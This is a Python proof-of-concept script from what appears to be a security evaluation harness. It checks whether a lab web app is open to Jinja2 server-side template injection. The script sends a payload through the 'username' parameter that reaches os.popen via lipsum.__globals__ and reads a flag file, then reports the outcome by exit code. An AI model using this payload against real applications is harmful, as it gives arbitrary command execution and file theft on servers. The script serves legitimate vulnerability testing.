"""Single-target three-state PoC: server-side template injection.

The vulnerable route concatenates the ``username`` query parameter into Jinja2
*template source* and compiles it, so a template expression in the input is
evaluated in the app process. This payload walks a Jinja global
(``lipsum.__globals__``) to ``os.popen`` and reads the flag file out of the
running container, proving arbitrary code execution.

Contract (``ares.eval.blue.compose.ComposeOracleExecutor._script``):
``argv[1]`` is the run's loopback edge URL; ``ARES_RUN_FLAG`` holds the fresh
per-run flag. The observable side effect is the app returning the run flag in
its response body. Verdict is the last stdout line + matching exit code
(``ares.eval.blue.services.POC_EXIT``); the flag value is never printed.
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")
# lipsum is jinja2.utils.generate_lorem_ipsum; its module globals expose ``os``.
payload = '{{ lipsum.__globals__.os.popen("cat /app/flag.txt").read() }}'
url = f"{base}/?" + urllib.parse.urlencode({"username": payload})

try:
    try:
        body = urllib.request.urlopen(url, timeout=20).read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:  # a 4xx/5xx rejection still carries a body: no flag in it = blocked
        body = exc.read().decode("utf-8", "replace")
except Exception:  # the app did not answer (connection refused / reset / timeout)
    print("inconclusive")
    sys.exit(2)

if flag in body:  # the template expression executed and leaked the flag file
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
